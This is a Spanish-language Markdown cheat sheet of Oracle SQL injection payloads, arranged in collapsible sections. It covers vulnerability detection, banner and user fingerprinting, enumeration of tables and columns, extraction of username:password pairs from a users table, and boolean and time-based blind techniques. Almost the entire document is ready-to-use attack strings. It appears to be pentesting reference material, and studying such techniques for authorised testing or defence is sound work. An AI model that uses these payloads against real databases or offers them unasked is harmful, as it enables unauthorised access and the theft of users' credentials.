.
> [!tip]- 🔍 Detección | `Confirmar si el parámetro es vulnerable a inyección SQL`
> ```sql
> '                                                /* Comillas simples */
> ' AND 1=1--                                      /* NULL test */
> ' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)--       /* Time-based */
> ' UNION SELECT NULL FROM dual--                  /* FROM dual */
> ```

> [!tip]- ℹ️ Versión y Motor | `Obtener banner, versión, usuario y SID de Oracle`
> ```sql
> ' UNION SELECT NULL,banner,NULL FROM v$version WHERE ROWNUM=1--  /* Banner de versión */
> ' UNION SELECT NULL,version,NULL FROM v$instance--               /* Versión detallada */
> ' UNION SELECT NULL,USER,NULL FROM dual--                        /* Usuario actual */
> ' UNION SELECT NULL,instance_name,NULL FROM v$instance--         /* SID de la instancia */
> ```

> [!tip]- 📦 Enumeración de Tablas | `Listar tablas del usuario actual y todas las accesibles`
> ```sql
> ' UNION SELECT NULL,LISTAGG(table_name,',') WITHIN GROUP(ORDER BY table_name),NULL FROM user_tables--  /* Tablas del usuario */
> ' UNION SELECT NULL,table_name,NULL FROM all_tables WHERE ROWNUM<=20--  /* Todas las tablas (top 20) */
> ```

> [!tip]- 📋 Enumeración de Columnas | `Obtener columnas de una tabla específica`
> ```sql
> ' UNION SELECT NULL,LISTAGG(column_name,',') WITHIN GROUP(ORDER BY column_name),NULL FROM user_tab_columns WHERE table_name='TABLE_NAME'--  /* Columnas de TABLE_NAME */
> ```

> [!tip]- 💾 Extracción de Datos | `Extraer datos de las tablas objetivo`
> ```sql
> ' UNION SELECT NULL,username||':'||password,NULL FROM users--  /* Datos con concatenación */
> ' UNION SELECT NULL,LISTAGG(username||':'||password,',') WITHIN GROUP(ORDER BY username),NULL FROM users--  /* Datos con LISTAGG */
> ```

> [!tip]- 🦯 Blind SQLi | `Técnicas booleanas y time-based sin respuesta visible`
> ```sql
> ' AND SUBSTR(USER,1,1)='A'--                                     /* Boolean - comparación de caracter */
> ' AND 1=(CASE WHEN SUBSTR(USER,1,1)='A' THEN DBMS_PIPE.RECEIVE_MESSAGE('a',5) ELSE 1 END)--  /* Time-based condicional */
> ```